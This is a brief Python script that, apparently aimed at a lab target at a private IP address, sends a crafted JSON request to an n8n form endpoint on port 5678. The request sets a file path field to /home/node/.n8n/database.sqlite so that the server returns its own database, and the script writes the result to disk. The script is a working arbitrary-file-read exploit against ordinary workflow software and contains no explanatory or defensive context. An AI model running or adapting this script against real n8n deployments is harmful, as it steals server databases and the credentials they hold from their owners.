import json
import urllib.request
import urllib.error

host = input("Target IP (default 10.130.154.72): ").strip()
if host == "":
    host = "10.130.154.72"

url = "http://" + host + ":5678/form/file-processor"
data = {
    "files": {
        "field-0": {
            "filepath": "/home/node/.n8n/database.sqlite",
            "originalFilename": "database.sqlite",
            "mimetype": "application/octet-stream",
            "size": 1
        }
    }
}

request = urllib.request.Request(url, data=json.dumps(data).encode())
request.add_header("Content-Type", "application/json")

try:
    response = urllib.request.urlopen(request, timeout=60)
    content = response.read()

    with open("database.sqlite", "wb") as f:
        f.write(content)

    print("Saved database.sqlite")
    print("Size:", len(content))
except urllib.error.HTTPError as e:
    print("HTTP:", e.code)
    print(e.read().decode(errors="replace"))
except Exception as e:
    print("Error:", e)
